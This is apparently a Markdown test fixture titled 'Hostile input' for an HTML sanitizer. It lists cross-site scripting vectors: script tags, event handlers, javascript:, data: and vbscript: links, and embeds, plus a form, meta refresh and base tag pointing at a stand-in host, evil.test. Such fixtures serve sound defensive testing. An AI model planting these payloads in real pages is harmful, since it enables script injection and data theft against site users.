# Hostile input

<script>alert('script tag')</script>

<img src="x" onerror="alert('onerror')">

<svg><script>alert('svg script')</script></svg>

<svg onload="alert('svg onload')"><circle r="10"/></svg>

<iframe src="https://evil.test"></iframe>

<div onclick="alert('onclick')">Click me</div>

<div style="background-image:url(javascript:alert(1))">Styled</div>

<form action="https://evil.test" method="post"><input name="secret"><button type="submit">Send</button></form>

[javascript link](javascript:alert&#40;1&#41;)

[javascript link two](javascript:void(0))

[data link](data:text/html,<script>alert(1)</script>)

<a href="vbscript:alert(1)">vbscript</a>

<object data="evil.swf"></object>

<embed src="evil.swf">

<meta http-equiv="refresh" content="0;url=https://evil.test">

<base href="https://evil.test/">

<link rel="stylesheet" href="https://evil.test/x.css">

<style>body { display: none }</style>

<textarea onfocus="alert(1)" autofocus></textarea>

<math><mtext><script>alert(1)</script></mtext></math>
